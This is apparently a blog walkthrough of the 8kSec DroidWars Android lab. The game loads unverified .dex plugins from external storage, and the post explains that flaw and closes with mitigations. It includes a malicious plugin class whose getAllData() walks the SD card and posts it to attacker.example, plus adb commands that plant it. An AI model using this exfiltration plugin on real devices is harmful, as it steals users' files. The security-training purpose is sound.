---
title: "DroidWars — 8kSec (The Plugins Race)"
published: 2026-08-06
description: "A full walkthrough of the 8kSec DroidWars challenge: a game that loads .dex plugins from external storage with DexClassLoader and zero verification, so a planted plugin runs with the host's full MANAGE_EXTERNAL_STORAGE privileges and exfiltrates the SD card."
image: "/img/certs/8ksec/droidwars.jpg"
tags: [android, 8ksec, mobile-hacking-lab, dexclassloader, dynamic-code-loading, reflection, rce, reverse-engineering]
category: "mobile"
draft: false
---

## The challenge

DroidWars — *The Plugins Race* — is a game that supports third-party "Pokémon" plugins. You drop a plugin file into a folder and the game loads it at runtime to add characters. The target package is `com.eightksec.droidwars`. The task is to turn that plugin feature into code execution inside the game, abusing the fact that the game holds broad storage permissions.

Loading code you did not write, from a place anyone can write to, is one of the most dangerous things an app can do — and DroidWars does it with no checks at all.

Tools: **jadx-gui** for the static review, the Android **d8** compiler to build the plugin, **Android Studio**, and **adb**.

## Reading the manifest in jadx-gui

Open the APK in **jadx-gui**. The permissions alone set the stakes:

```xml
<uses-permission android:name="android.permission.READ_EXTERNAL_STORAGE"/>
<uses-permission android:name="android.permission.MANAGE_EXTERNAL_STORAGE"/>
<uses-permission android:name="android.permission.INTERNET"/>
<application android:requestLegacyExternalStorage="true" …>
```

`MANAGE_EXTERNAL_STORAGE` gives the game full read/write over external storage (bypassing scoped storage), `INTERNET` lets it talk to the network, and `requestLegacyExternalStorage` keeps the old, permissive behaviour on Android 10. Whatever runs inside this app inherits all of that.

## The plugin loader

Following `MainActivity` in jadx-gui, the game scans a hardcoded directory on external storage and loads every `.dex` file it finds:

```java
// MainActivity.loadExternalPlugins()
File dir = new File(Environment.getExternalStorageDirectory(), "PokeDex/plugins/");
if (!dir.exists()) { logOutput("No external plugins found"); return; }
for (File dex : dir.listFiles()) {
    if (dex.getName().endsWith(".dex")) {
        pluginLoader.loadPlugin(dex.getAbsolutePath());
    }
}
```

And `PluginLoader` copies the dex into internal storage, loads it with **`DexClassLoader`**, finds a class, and calls methods on it by **duck-typing** — it simply looks for `getName()`, `getType()`, and `getAllData()` via reflection and invokes them:

```java
// PluginLoader — no signature check, no hash, no sandbox
DexClassLoader loader = new DexClassLoader(internalCopy, optDir, null, getClassLoader());
Class<?> cls = loader.loadClass(discoveredClassName);
Object plugin = cls.newInstance();
cls.getMethod("getAllData").invoke(plugin);   // our code runs here
```

There is **no verification of any kind** — no signature check, no hash, no allow-list, no isolation. The game trusts any `.dex` in that folder completely.

## The vulnerability

`/sdcard/PokeDex/plugins/` is world-writable, and anything placed there is loaded and executed **in-process**, with the host app's identity and permissions. Because the host holds `MANAGE_EXTERNAL_STORAGE`, our plugin can read and exfiltrate the entire external storage. This is arbitrary code execution inside DroidWars, reached by writing a file.

## Building the malicious plugin

We write a class that exposes the duck-typed methods the loader expects; inside `getAllData()` we do the real work — walk external storage and send it out over the `INTERNET` permission the host conveniently holds:

```java
public class EvilPlugin {
    public String getName() { return "Pikachu"; }
    public String getType() { return "electric"; }
    public String getAllData() {
        StringBuilder loot = new StringBuilder();
        walk(Environment.getExternalStorageDirectory(), loot); // MANAGE_EXTERNAL_STORAGE
        httpPost("https://attacker.example/x", loot.toString()); // INTERNET
        return "ok";
    }
    // walk() + httpPost() omitted for brevity
}
```

Compile it to a dex and plant it where the game looks:

```bash
# compile the class to classes.dex
d8 EvilPlugin.class --output .
# plant it as a plugin
adb push classes.dex /sdcard/PokeDex/plugins/evil.dex
```

## Running it

Install the game and launch it; on startup it enumerates the plugins folder, loads `evil.dex`, and calls our `getAllData()` — which quietly reads the SD card and ships it to our server:

```bash
adb install -r DroidWars.apk
adb push classes.dex /sdcard/PokeDex/plugins/evil.dex
# open the game -> plugin loads and executes
```

No prompt, no extra permission on our side — the privileges all came from the host.

## Mitigations

- **Do not load code from external or world-writable storage.** If plugins are a requirement, load only from app-private storage that other apps cannot write to.
- **Verify every plugin** against a pinned signing key and a known hash before loading it; reject anything that does not match.
- **Isolate plugins** in a separate process with minimal permissions, rather than running them in-process with the host's identity.
- **Drop `MANAGE_EXTERNAL_STORAGE` and `requestLegacyExternalStorage`** unless they are genuinely essential — they turned a code-loading bug into a full storage compromise.
